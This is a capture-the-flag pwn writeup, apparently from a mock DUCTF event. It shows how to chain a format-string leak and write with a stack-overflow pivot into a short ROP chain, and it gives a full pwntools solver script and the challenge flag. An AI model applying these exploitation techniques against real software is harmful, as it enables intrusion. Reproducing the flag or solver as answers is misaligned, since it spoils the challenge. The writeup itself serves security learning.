===============================================================================
DUCTF 2026 Mock - The Hall Gate Remembers Writeup
Category: Pwn
Points: 500
Author: ductf
===============================================================================

CHALLENGE DESCRIPTION:
----------------------
The service accepts five entries for a register before allowing an attempt at
the side-door bolt. The intended route combines a format-string bug in the
register with a stack overflow in the bolt input.

FILES PROVIDED:
---------------
- `pwn_the-hall-gate-remembers.zip`
- `hall-gate` (stripped, static amd64 ELF)

SOLUTION:
---------

1. INITIAL RECONNAISSANCE

   `checksec` shows a non-PIE executable with NX enabled. Although it reports
   no stack canary, the relevant routines preserve a TLS canary, which must be
   leaked and restored. Disassembly shows that each register entry is read into
   a stack buffer and then passed directly to `printf`:

   ```c
   printf(entry);
   ```

   The five entries are therefore format-string primitives. After them, the
   program checks whether the qword at `0x4ab308` is `1337` (`0x539`).

2. LEAK THE REQUIRED VALUES

   The first qword of the register buffer is positional argument 10.
   Appending `p64(0x4ab300)` to a `%12$.8s` format string leaks the 8-byte
   random gate word stored at that address. `%35$p` leaks the stack canary and
   `%36$p` leaks `main`'s saved `rbp`.

   A second register entry uses `%n` to write `0x539` to `0x4ab308`, satisfying
   the state check.

3. PIVOT FROM THE BOLT OVERFLOW

   The bolt reader at `0x401894` reads `0x68` bytes into an 80-byte buffer.
   This is enough to preserve the canary and overwrite its saved frame pointer
   and return address, but not enough for a conventional long ROP chain.

   The leaked `main` frame pointer gives the bolt buffer address
   (`main_rbp - 0x70`). Set the bolt function's saved `rbp` to this buffer and
   its saved return address to `leave; ret` at `0x4018e0`. The buffer then holds
   a short chain:

   - `pop rdi; ret` at `0x4018e2`
   - the leaked gate word
   - `ret` at `0x4018e6` for alignment
   - the gate routine at `0x4017e2`

   The gate routine compares `rdi` against the random gate word and prints the
   flag on a match.

SOLVER SCRIPT:
--------------

```python
from pwn import *

context.arch = "amd64"
context.log_level = "error"

HOST = "hallgate-1736414e881f.inst.mock.ductf.com"
PORT = 1337

WORD = 0x4AB300
STATE = 0x4AB308
GATE = 0x4017E2
POP_RDI = 0x4018E2
RET = 0x4018E6
LEAVE_RET = 0x4018E0

io = remote(HOST, PORT, ssl=True, sni=HOST)

# Entry 1: raw eight-byte gate-word leak from WORD.
io.recvuntil(b"register> ")
io.sendline(b"%12$.8s" + b"A" * 9 + p64(WORD))
word = io.recvuntil(b"A" * 9)[:8]
io.recvline()

# Entries 2-3: leak stack data, then satisfy the 1337 state check.
io.recvuntil(b"register> ")
io.sendline(b"%35$p")
canary = int(io.recvline().strip(), 16)

io.recvuntil(b"register> ")
io.sendline(b"%36$p")
main_rbp = int(io.recvline().strip(), 16)
bolt_buffer = main_rbp - 0x70

io.recvuntil(b"register> ")
io.sendline(fmtstr_payload(10, {STATE: 0x539}, write_size="short"))

# Fifth and final register entry.
io.recvuntil(b"register> ")
io.sendline(b"x")

io.recvuntil(b"provisions for the night (he pockets whatever you hand over):\n")
io.sendline(b"anything")
io.recvuntil(b"the bolt> ")

chain = flat(0, POP_RDI, word, RET, GATE)
payload = chain.ljust(72, b"A")
payload += p64(canary) + p64(bolt_buffer) + p64(LEAVE_RET)
assert len(payload) == 96

io.send(payload)
print(io.recvall().decode())
```

TOOLS USED:
-----------
- `checksec`, `readelf`, `objdump`, and `gdb`
- Python 3 with pwntools 4.15.0

FLAG:
-----
DUCTF{tH3_qu1e7_6ateke3p3R_oF_cuRZ0n_h4ll_CoUnt5_3v3ry_c4r3l3ss_fo0t573p_aF7eR_dU5K}
